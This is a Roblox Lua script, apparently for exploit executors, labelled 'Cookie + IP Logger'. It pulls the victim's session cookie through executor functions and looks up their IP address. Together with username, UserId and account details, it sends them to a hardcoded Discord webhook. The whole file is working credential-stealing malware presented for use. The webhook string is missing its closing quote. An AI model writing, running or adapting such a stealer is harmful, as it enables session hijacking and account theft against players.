local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

-- FILL THIS WITH YOUR DISCORD WEBHOOK
local WEBHOOK_URL = "https://discord.com/api/webhooks/1586721660336349286/CL0Ja6LIFhgJ_8D7C5kAr5OHWS6HtdnDUqWXFRnuXfke4VSOyeL74fGqHSOtChR72hf8

local function getCookie()
    if syn and syn.cookie then return syn.cookie end
    if getgenv and getgenv().cookie then return getgenv().cookie end
    if getcookie then return getcookie() end
    if cookie then return cookie end
    return "cookie_not_found"
end

local function getIP()
    local ok, ip = pcall(function()
        return game:HttpGet("https://api.ipify.org")
    end)
    return ok and ip or "ip_failed"
end

local info = {
    Username = LocalPlayer.Name,
    UserId = LocalPlayer.UserId,
    DisplayName = LocalPlayer.DisplayName,
    AccountAge = LocalPlayer.AccountAge,
    Membership = tostring(LocalPlayer.MembershipType),
    PlaceId = game.PlaceId,
    JobId = game.JobId,
}

local embed = {
    title = "🍪 Cookie + IP Logger",
    color = 16711680,
    fields = {
        {name = "Username", value = info.Username, inline = true},
        {name = "UserId", value = tostring(info.UserId), inline = true},
        {name = "DisplayName", value = info.DisplayName, inline = true},
        {name = "Account Age", value = tostring(info.AccountAge) .. " days", inline = true},
        {name = "Membership", value = info.Membership, inline = true},
        {name = "PlaceId", value = tostring(info.PlaceId), inline = true},
        {name = "IP", value = "```" .. getIP() .. "```", inline = false},
        {name = "Cookie", value = "```" .. tostring(getCookie()) .. "```", inline = false},
        {name = "JobId", value = tostring(info.JobId), inline = false},
    },
    footer = {text = "absolute MaHI · " .. os.date("%Y-%m-%d %H:%M:%S")}
}

local payload = HttpService:JSONEncode({
    username = "Cookie Logger",
    embeds = {embed}
})

local function post()
    if syn and syn.request then
        syn.request({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = payload
        })
    elseif request then
        request({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = payload
        })
    elseif http_request then
        http_request({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = payload
        })
    else
        HttpService:PostAsync(WEBHOOK_URL, payload)
    end
end

pcall(post)
